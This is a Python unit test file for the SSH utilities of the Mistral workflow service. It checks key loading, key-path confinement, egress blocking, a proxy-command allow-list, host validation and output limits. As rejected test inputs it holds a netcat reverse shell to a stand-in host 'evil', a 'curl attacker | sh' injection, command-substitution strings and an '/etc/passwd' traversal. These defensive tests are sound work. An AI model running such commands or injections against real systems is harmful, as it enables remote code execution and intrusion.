# Copyright 2025 - OVH SAS
#
#    Licensed under the Apache License, Version 2.0 (the "License");
#    you may not use this file except in compliance with the License.
#    You may obtain a copy of the License at
#
#        http://www.apache.org/licenses/LICENSE-2.0
#
#    Unless required by applicable law or agreed to in writing, software
#    distributed under the License is distributed on an "AS IS" BASIS,
#    WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
#    See the License for the specific language governing permissions and
#    limitations under the License.

import io
import itertools
import os
import shutil
import socket
import subprocess
import tempfile
import unittest
from unittest import mock

import fixtures
from paramiko.ecdsakey import ECDSAKey
from paramiko.ed25519key import Ed25519Key
from paramiko.rsakey import RSAKey
from paramiko.ssh_exception import SSHException

from mistral.actions import std_actions as std
from mistral import exceptions as exc
from mistral.tests.unit import base
from mistral.utils import egress
from mistral.utils import ssh_utils


class SSHUtilsTest(base.BaseTest):
    """Tests for ssh_utils multi-key-type support (RSA, ECDSA, Ed25519)."""

    def test_to_paramiko_private_key_rsa_from_string(self):
        """RSA key passed as string is loaded successfully."""
        key = RSAKey.generate(2048)
        buf = io.StringIO()
        key.write_private_key(buf)
        key_pem = buf.getvalue()

        result = ssh_utils._to_paramiko_private_key(
            private_key_filename=None,
            private_key=key_pem,
        )

        self.assertIsNotNone(result)
        self.assertIsInstance(result, RSAKey)

    def test_to_paramiko_private_key_ecdsa_from_string(self):
        """ECDSA key passed as string is loaded successfully."""
        key = ECDSAKey.generate()
        buf = io.StringIO()
        key.write_private_key(buf)
        key_pem = buf.getvalue()

        result = ssh_utils._to_paramiko_private_key(
            private_key_filename=None,
            private_key=key_pem,
        )

        self.assertIsNotNone(result)
        self.assertIsInstance(result, ECDSAKey)

    @unittest.skipUnless(
        shutil.which('ssh-keygen'), 'ssh-keygen not available'
    )
    def test_to_paramiko_private_key_ed25519_from_string(self):
        """Ed25519 key passed as string is loaded."""
        with tempfile.TemporaryDirectory() as tmpdir:
            key_path = os.path.join(tmpdir, 'id_ed25519')
            subprocess.run(
                [
                    'ssh-keygen',
                    '-t',
                    'ed25519',
                    '-f',
                    key_path,
                    '-N',
                    '',
                    '-q',
                ],
                check=True,
                capture_output=True,
            )
            with open(key_path) as f:
                key_pem = f.read()

        result = ssh_utils._to_paramiko_private_key(
            private_key_filename=None,
            private_key=key_pem,
        )

        self.assertIsNotNone(result)
        self.assertIsInstance(result, Ed25519Key)

    def test_to_paramiko_private_key_tries_rsa_then_ecdsa_then_ed25519(self):
        """Key types are tried in order; first success is returned."""
        with mock.patch.object(RSAKey, 'from_private_key') as rsa_from:
            with mock.patch.object(ECDSAKey, 'from_private_key') as ecdsa_from:
                with mock.patch.object(
                    Ed25519Key, 'from_private_key'
                ) as ed_from:
                    rsa_from.side_effect = SSHException('not RSA')
                    ecdsa_from.side_effect = SSHException('not ECDSA')
                    fake_key = mock.Mock()
                    ed_from.return_value = fake_key

                    result = ssh_utils._to_paramiko_private_key(
                        private_key_filename=None,
                        private_key='some-key-content',
                    )

                    self.assertIs(result, fake_key)
                    rsa_from.assert_called_once()
                    ecdsa_from.assert_called_once()
                    ed_from.assert_called_once()

    def test_to_paramiko_private_key_invalid_raises_last_exception(self):
        """When key is invalid for all types, the last exception is raised."""
        try:
            ssh_utils._to_paramiko_private_key(
                private_key_filename=None,
                private_key='not-a-valid-key',
            )
            self.fail('Expected SSHException or OSError to be raised')
        except (SSHException, OSError):
            pass

    def test_to_paramiko_private_key_rsa_from_file(self):
        """RSA key loaded from file via private_key_filename."""
        key_dir = self.useFixture(fixtures.TempDir()).path
        self.override_config(
            'private_key_dir', key_dir, group='action_std_ssh'
        )
        RSAKey.generate(2048).write_private_key_file(
            os.path.join(key_dir, 'my_key')
        )

        result = ssh_utils._to_paramiko_private_key(
            private_key_filename='my_key',
        )

        self.assertIsInstance(result, RSAKey)

    def test_to_paramiko_private_key_no_key_returns_none(self):
        """When no key material is provided, None is returned."""
        result = ssh_utils._to_paramiko_private_key(
            private_key_filename=None,
            private_key=None,
        )

        self.assertIsNone(result)


class SSHPrivateKeyPathTest(base.BaseTest):
    def setUp(self):
        super(SSHPrivateKeyPathTest, self).setUp()

        self.tmp_dir = os.path.realpath(
            self.useFixture(fixtures.TempDir()).path
        )
        self.key_dir = os.path.join(self.tmp_dir, 'keys')
        os.mkdir(self.key_dir)

        self.override_config(
            'private_key_dir', self.key_dir, group='action_std_ssh'
        )

    def _assert_rejected(self, filename):
        with mock.patch.object(RSAKey, 'from_private_key_file') as rsa_from:
            self.assertRaises(
                exc.DataAccessException,
                ssh_utils._to_paramiko_private_key,
                filename,
            )

            rsa_from.assert_not_called()

    def _assert_loaded_from(self, filename, expected_path):
        with mock.patch.object(RSAKey, 'from_private_key_file') as rsa_from:
            rsa_from.return_value = mock.Mock()

            ssh_utils._to_paramiko_private_key(
                private_key_filename=filename,
            )

            rsa_from.assert_called_once_with(
                filename=expected_path,
                password=None,
            )

    def test_plain_filename_is_resolved_in_key_dir(self):
        self._assert_loaded_from(
            'my_key', os.path.join(self.key_dir, 'my_key')
        )

    def test_subdirectory_of_key_dir_is_allowed(self):
        self._assert_loaded_from(
            'project/my_key', os.path.join(self.key_dir, 'project', 'my_key')
        )

    def test_absolute_path_inside_key_dir_is_allowed(self):
        key_path = os.path.join(self.key_dir, 'my_key')

        self._assert_loaded_from(key_path, key_path)

    def test_absolute_path_outside_key_dir_is_rejected(self):
        for filename in (
            '/etc/mistral/deploy_key',
            os.path.join(self.tmp_dir, 'other_key'),
        ):
            self._assert_rejected(filename)

    def test_path_traversal_is_rejected(self):
        for filename in (
            '../../../etc/passwd',
            '../other_key',
            'project/../../other_key',
        ):
            self._assert_rejected(filename)

    def test_prefix_sibling_directory_is_rejected(self):
        os.mkdir(self.key_dir + '-other')

        self._assert_rejected('../keys-other/my_key')
        self._assert_rejected(self.key_dir + '-other/my_key')

    def test_symlink_escaping_key_dir_is_rejected(self):
        outside = os.path.join(self.tmp_dir, 'deploy_key')
        open(outside, 'w').close()
        os.symlink(outside, os.path.join(self.key_dir, 'link'))

        self._assert_rejected('link')

    def test_symlinked_key_dir_is_followed(self):
        link_dir = os.path.join(self.tmp_dir, 'link_dir')
        os.symlink(self.key_dir, link_dir)
        self.override_config(
            'private_key_dir', link_dir, group='action_std_ssh'
        )

        self._assert_loaded_from(
            'my_key', os.path.join(self.key_dir, 'my_key')
        )

    def test_default_key_dir_is_home_ssh(self):
        self.override_config(
            'private_key_dir', '~/.ssh', group='action_std_ssh'
        )

        self._assert_loaded_from(
            'my_key',
            os.path.join(
                os.path.realpath(os.path.expanduser('~/.ssh')), 'my_key'
            ),
        )


@mock.patch.object(
    egress.socket,
    'getaddrinfo',
    return_value=[(None, None, None, '', ('127.0.0.1', 22))],
)
class SSHEgressTest(base.BaseTest):
    @mock.patch('mistral.utils.ssh_utils._connect')
    def test_execute_command_blocked_host(self, mock_connect, gai):
        self.assertRaises(
            exc.UrlNotAllowedException,
            ssh_utils.execute_command,
            'ls',
            'localhost',
            'user',
        )

        gai.assert_called_once_with('localhost', 22)
        mock_connect.assert_not_called()

    @mock.patch('paramiko.SSHClient')
    def test_execute_command_via_gateway_blocked_gateway(
        self, mock_client, gai
    ):
        self.assertRaises(
            exc.UrlNotAllowedException,
            ssh_utils.execute_command_via_gateway,
            'ls',
            'target',
            'user',
            None,
            'localhost',
        )

        gai.assert_called_once_with('localhost', 22)
        mock_client.assert_not_called()

    @mock.patch.object(ssh_utils, '_cleanup')
    @mock.patch.object(ssh_utils, '_execute_command', return_value=(0, 'ok'))
    @mock.patch.object(ssh_utils, '_connect')
    @mock.patch('paramiko.SSHClient')
    def test_execute_command_via_gateway_host_not_resolved(
        self, mock_client, *args
    ):
        gai = args[-1]
        gai.return_value = [(None, None, None, '', ('203.0.113.10', 22))]

        ssh_utils.execute_command_via_gateway(
            'ls', 'target', 'user', None, 'gateway'
        )

        gai.assert_called_once_with('gateway', 22)

    @mock.patch('paramiko.ProxyCommand')
    @mock.patch('paramiko.SSHClient')
    def test_execute_command_via_gateway_proxy_command_skips_check(
        self, mock_client, mock_proxy_cmd, gai
    ):
        self.override_config(
            'allowed_proxy_commands', ['nc gateway 22'], group='action_std_ssh'
        )

        with (
            mock.patch.object(ssh_utils, '_connect'),
            mock.patch.object(ssh_utils, '_cleanup'),
            mock.patch.object(
                ssh_utils, '_execute_command', return_value=(0, 'ok')
            ),
        ):
            ssh_utils.execute_command_via_gateway(
                'ls',
                'target',
                'user',
                None,
                'localhost',
                proxy_command='nc gateway 22',
            )

        gai.assert_not_called()

    @mock.patch('mistral.utils.ssh_utils._execute_command')
    @mock.patch('mistral.utils.ssh_utils._connect')
    def test_execute_command_allowed_host(self, mock_connect, mock_exec, gai):
        gai.return_value = [(None, None, None, '', ('203.0.113.10', 22))]
        mock_exec.return_value = (0, 'ok')

        ret = ssh_utils.execute_command('ls', 'example.com', 'user')

        self.assertEqual((0, 'ok'), ret)
        mock_connect.assert_called_once()


class SSHProxyCommandAllowlistTest(base.BaseTest):
    """The std.ssh_proxied proxy_command is an RCE vector.

    paramiko.ProxyCommand runs the string as a local subprocess on the
    executor before SSH auth, so execute_command_via_gateway must only
    run a proxy_command that an operator has explicitly allow-listed via
    [action_std_ssh] allowed_proxy_commands (empty by default).
    """

    @mock.patch('paramiko.ProxyCommand')
    def test_proxy_command_rejected_by_default(self, mock_proxy_cmd):
        # Default allowed_proxy_commands is empty: any value is rejected,
        # and no local subprocess is ever spawned.
        self.assertRaises(
            exc.ActionException,
            ssh_utils.execute_command_via_gateway,
            'ls',
            'target',
            'user',
            None,
            'gateway',
            proxy_command='touch /tmp/pwned',
        )

        mock_proxy_cmd.assert_not_called()

    @mock.patch('paramiko.ProxyCommand')
    def test_proxy_command_not_in_allowlist_rejected(self, mock_proxy_cmd):
        self.override_config(
            'allowed_proxy_commands', ['nc gateway 22'], group='action_std_ssh'
        )

        self.assertRaises(
            exc.ActionException,
            ssh_utils.execute_command_via_gateway,
            'ls',
            'target',
            'user',
            None,
            'gateway',
            proxy_command='nc evil 4444 -e /bin/sh',
        )

        mock_proxy_cmd.assert_not_called()

    @mock.patch('mistral.utils.ssh_utils._cleanup')
    @mock.patch('mistral.utils.ssh_utils._execute_command')
    @mock.patch('mistral.utils.ssh_utils._connect')
    @mock.patch('paramiko.SSHClient')
    @mock.patch('paramiko.ProxyCommand')
    def test_allow_listed_proxy_command_is_used(
        self,
        mock_proxy_cmd,
        mock_ssh_client,
        mock_connect,
        mock_exec,
        mock_cleanup,
    ):
        self.override_config(
            'allowed_proxy_commands', ['nc gateway 22'], group='action_std_ssh'
        )
        mock_exec.return_value = (0, 'ok')

        ret = ssh_utils.execute_command_via_gateway(
            'ls',
            'target',
            'user',
            None,
            'gateway',
            proxy_command='nc gateway 22',
        )

        # The exact allow-listed command reaches paramiko.
        mock_proxy_cmd.assert_called_once_with('nc gateway 22')
        self.assertEqual((0, 'ok'), ret)

    @mock.patch('paramiko.SSHClient')
    def test_connect_does_not_use_implicit_keys(self, mock_ssh_client):
        ssh_utils._connect('host', 'user')

        kwargs = mock_ssh_client.return_value.connect.call_args.kwargs
        self.assertFalse(kwargs['look_for_keys'])
        self.assertFalse(kwargs['allow_agent'])


@mock.patch.object(egress, 'validate_host', return_value=['203.0.113.10'])
@mock.patch.object(ssh_utils, '_cleanup')
@mock.patch.object(ssh_utils, '_execute_command', return_value=(0, 'ok'))
@mock.patch.object(ssh_utils, '_connect')
@mock.patch('paramiko.SSHClient')
class SSHProxiedHostTest(base.BaseTest):
    def test_injection_rejected_before_gateway_connection(
        self, mock_ssh_client, *_
    ):
        for host in (
            'x; curl attacker | sh',
            'x$(id)',
            'x`id`',
            'x\nid',
            'x id',
            'x|id',
            'x&id',
            '-oProxyCommand=id',
            '-e/bin/sh',
            'host.',
            '.host',
            'host-',
            'a..b',
            '_x',
            '[::1]',
            'fe80::1%eth0',
            '',
            'a' * 64,
            None,
        ):
            self.assertRaises(
                exc.ActionException,
                ssh_utils.execute_command_via_gateway,
                'ls',
                host,
                'user',
                None,
                'gateway',
            )

        mock_ssh_client.assert_not_called()

    def test_valid_hosts_are_proxied(self, mock_ssh_client, *_):
        transport = mock_ssh_client.return_value.get_transport.return_value
        exec_command = transport.open_session.return_value.exec_command

        for host in (
            'target',
            'node-1.example.com',
            'node_1',
            '10.0.0.1',
            '2001:db8::1',
            '::1',
            'a' * 63,
        ):
            exec_command.reset_mock()

            ssh_utils.execute_command_via_gateway(
                'ls', host, 'user', None, 'gateway'
            )

            exec_command.assert_called_once_with('nc %s 22' % host)

    def test_validate_host_literal_rejects_long_hostname(self, *_):
        host = '.'.join(['a' * 63] * 4)

        self.assertEqual(255, len(host))
        self.assertRaises(
            exc.ActionException, ssh_utils._validate_host_literal, host
        )


class FakeChannel(object):
    def __init__(self, stdout=(), stderr=(), exited=True):
        self.stdout = list(stdout)
        self.stderr = list(stderr)
        self.exited = exited

    def recv_ready(self):
        return bool(self.stdout)

    def recv(self, size):
        return self.stdout.pop(0)

    def recv_stderr_ready(self):
        return bool(self.stderr)

    def recv_stderr(self, size):
        return self.stderr.pop(0)

    def exit_status_ready(self):
        return self.exited

    def exec_command(self, cmd):
        pass

    def recv_exit_status(self):
        return 0


class EndlessChannel(FakeChannel):
    def recv_ready(self):
        return True

    def recv(self, size):
        return b'x'


class SSHOutputBoundsTest(base.BaseTest):
    def test_read_output_reads_stdout_and_stderr(self):
        chan = FakeChannel(stdout=[b'o1', b'o2'], stderr=[b'e1', b'e2'])

        self.assertEqual(('o1o2', 'e1e2'), ssh_utils._read_output(chan))

    def test_read_output_too_large(self):
        self.override_config(
            'max_output_size_bytes', 10, group='action_std_ssh'
        )
        chan = FakeChannel(stdout=[b'x' * 6], stderr=[b'x' * 6])

        e = self.assertRaises(
            exc.ActionException, ssh_utils._read_output, chan
        )

        self.assertIn('too large', str(e))

    def test_read_output_size_check_disabled(self):
        self.override_config(
            'max_output_size_bytes', 0, group='action_std_ssh'
        )
        chan = FakeChannel(stdout=[b'x' * 6000000])

        stdout, _ = ssh_utils._read_output(chan)

        self.assertEqual(6000000, len(stdout))

    @mock.patch.object(ssh_utils.time, 'monotonic')
    def test_read_output_endless_stream_times_out(self, monotonic):
        self.override_config(
            'max_output_size_bytes', 0, group='action_std_ssh'
        )
        self.override_config('exec_timeout', 10, group='action_std_ssh')
        monotonic.side_effect = itertools.count()

        e = self.assertRaises(
            exc.ActionException, ssh_utils._read_output, EndlessChannel()
        )

        self.assertIn('did not finish within 10 seconds', str(e))

    @mock.patch.object(ssh_utils.select, 'select')
    @mock.patch.object(ssh_utils.time, 'monotonic')
    def test_read_output_silent_server_times_out(self, monotonic, select):
        self.override_config('exec_timeout', 5, group='action_std_ssh')
        monotonic.side_effect = itertools.count()
        chan = FakeChannel(exited=False)

        self.assertRaises(exc.ActionException, ssh_utils._read_output, chan)

        self.assertTrue(select.called)

        for call in select.call_args_list:
            self.assertEqual([chan], call.args[0])
            self.assertLessEqual(call.args[3], 1.0)

    @mock.patch('paramiko.SSHClient')
    def test_connect_uses_connect_timeout(self, mock_ssh_client):
        ssh_utils._connect('host', 'user')

        kwargs = mock_ssh_client.return_value.connect.call_args.kwargs
        self.assertEqual(30, kwargs['timeout'])
        self.assertEqual(30, kwargs['banner_timeout'])
        self.assertEqual(30, kwargs['auth_timeout'])

    @mock.patch('paramiko.SSHClient')
    def test_connect_timeout_disabled(self, mock_ssh_client):
        self.override_config('connect_timeout', 0, group='action_std_ssh')

        ssh_utils._connect('host', 'user')

        kwargs = mock_ssh_client.return_value.connect.call_args.kwargs
        self.assertIsNone(kwargs['timeout'])

    @mock.patch.object(egress, 'validate_host', return_value=['203.0.113.10'])
    @mock.patch('paramiko.SSHClient')
    def test_gateway_connect_uses_connect_timeout(self, mock_ssh_client, _):
        transport = mock_ssh_client.return_value.get_transport.return_value
        transport.open_session.return_value = FakeChannel(stdout=[b'ok'])

        ssh_utils.execute_command_via_gateway(
            'ls', 'target', 'user', None, 'gateway'
        )

        connect = mock_ssh_client.return_value.connect
        self.assertEqual(2, connect.call_count)

        for call in connect.call_args_list:
            self.assertEqual(30, call.kwargs['timeout'])

        for call in transport.open_session.call_args_list:
            self.assertEqual(30, call.kwargs['timeout'])

    @mock.patch.object(egress, 'validate_host', return_value=['203.0.113.10'])
    @mock.patch('paramiko.SSHClient')
    def test_ssh_action_reports_too_large_output(self, mock_ssh_client, _):
        self.override_config(
            'max_output_size_bytes', 10, group='action_std_ssh'
        )
        transport = mock_ssh_client.return_value.get_transport.return_value
        transport.open_session.return_value = FakeChannel(stdout=[b'x' * 11])

        e = self.assertRaises(
            exc.ActionException,
            std.SSHAction('ls', 'host', 'user').run,
            None,
        )

        self.assertIn('too large', str(e))
        mock_ssh_client.return_value.close.assert_called_once()


def _answers(*ips):
    return [
        (socket.AF_INET, socket.SOCK_STREAM, 6, '', (ip, 22)) for ip in ips
    ]


@mock.patch.object(ssh_utils, '_cleanup')
@mock.patch.object(ssh_utils, '_execute_command', return_value=(0, 'ok'))
@mock.patch('paramiko.SSHClient')
@mock.patch.object(socket, 'getaddrinfo')
class SSHPinningTest(base.BaseTest):
    def test_execute_command_connects_to_checked_address(
        self, gai, mock_client, *_
    ):
        gai.side_effect = [_answers('203.0.113.10'), _answers('127.0.0.1')]

        ssh_utils.execute_command('ls', 'example.com', 'user')

        gai.assert_called_once_with('example.com', 22)
        connect = mock_client.return_value.connect
        connect.assert_called_once()
        self.assertEqual('203.0.113.10', connect.call_args.args[0])

    def test_execute_command_next_address_on_failure(
        self, gai, mock_client, *_
    ):
        gai.return_value = _answers('203.0.113.10', '203.0.113.11')
        connect = mock_client.return_value.connect
        connect.side_effect = [ConnectionRefusedError(), None]

        ssh_utils.execute_command('ls', 'example.com', 'user')

        self.assertEqual(
            ['203.0.113.10', '203.0.113.11'],
            [c.args[0] for c in connect.call_args_list],
        )

    def test_execute_command_auth_error_is_not_retried(
        self, gai, mock_client, *_
    ):
        gai.return_value = _answers('203.0.113.10', '203.0.113.11')
        connect = mock_client.return_value.connect
        connect.side_effect = SSHException('auth failed')

        self.assertRaises(
            SSHException, ssh_utils.execute_command, 'ls', 'example.com', 'u'
        )

        connect.assert_called_once()

    def test_execute_command_unresolved_host(self, gai, mock_client, *_):
        gai.side_effect = socket.gaierror

        self.assertRaises(
            OSError, ssh_utils.execute_command, 'ls', 'example.com', 'user'
        )

        mock_client.assert_not_called()

    def test_gateway_connects_to_checked_address(self, gai, mock_client, *_):
        gai.side_effect = [_answers('203.0.113.10'), _answers('127.0.0.1')]

        with mock.patch.object(ssh_utils, '_connect') as mock_connect:
            ssh_utils.execute_command_via_gateway(
                'ls', 'target', 'user', None, 'gateway.example.com'
            )

        gai.assert_called_once_with('gateway.example.com', 22)
        connect = mock_client.return_value.connect
        connect.assert_called_once()
        self.assertEqual('203.0.113.10', connect.call_args.args[0])
        self.assertEqual('target', mock_connect.call_args.args[0])

    def test_gateway_unresolved_host(self, gai, mock_client, *_):
        gai.side_effect = socket.gaierror

        self.assertRaises(
            OSError,
            ssh_utils.execute_command_via_gateway,
            'ls',
            'target',
            'user',
            None,
            'gateway.example.com',
        )

        mock_client.return_value.connect.assert_not_called()
